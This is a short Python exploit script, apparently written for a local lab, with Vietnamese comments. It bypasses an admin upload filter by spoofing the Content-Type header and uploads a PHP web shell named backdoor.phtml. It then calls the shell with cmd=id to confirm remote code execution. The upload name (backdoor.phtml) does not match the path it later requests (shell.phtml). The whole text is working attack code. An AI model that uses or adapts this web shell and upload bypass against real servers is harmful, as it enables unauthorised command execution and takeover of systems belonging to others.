import requests

url = "http://localhost/admin/upload.php"
cookies = {"PHPSESSID": "c89979da0e8086cac8d46e085a5c3b17"}

payload = '<?php system($_GET["cmd"]); ?>'
files = {
    "file": ("backdoor.phtml", payload, "image/png")  # giả mạo Content-Type ngay trong code
}

r = requests.post(url, cookies=cookies, files=files)
print(r.text)

# Kiểm chứng RCE
r2 = requests.get("http://localhost/uploads/shell.phtml", params={"cmd": "id"}, cookies=cookies)
print(r2.text)
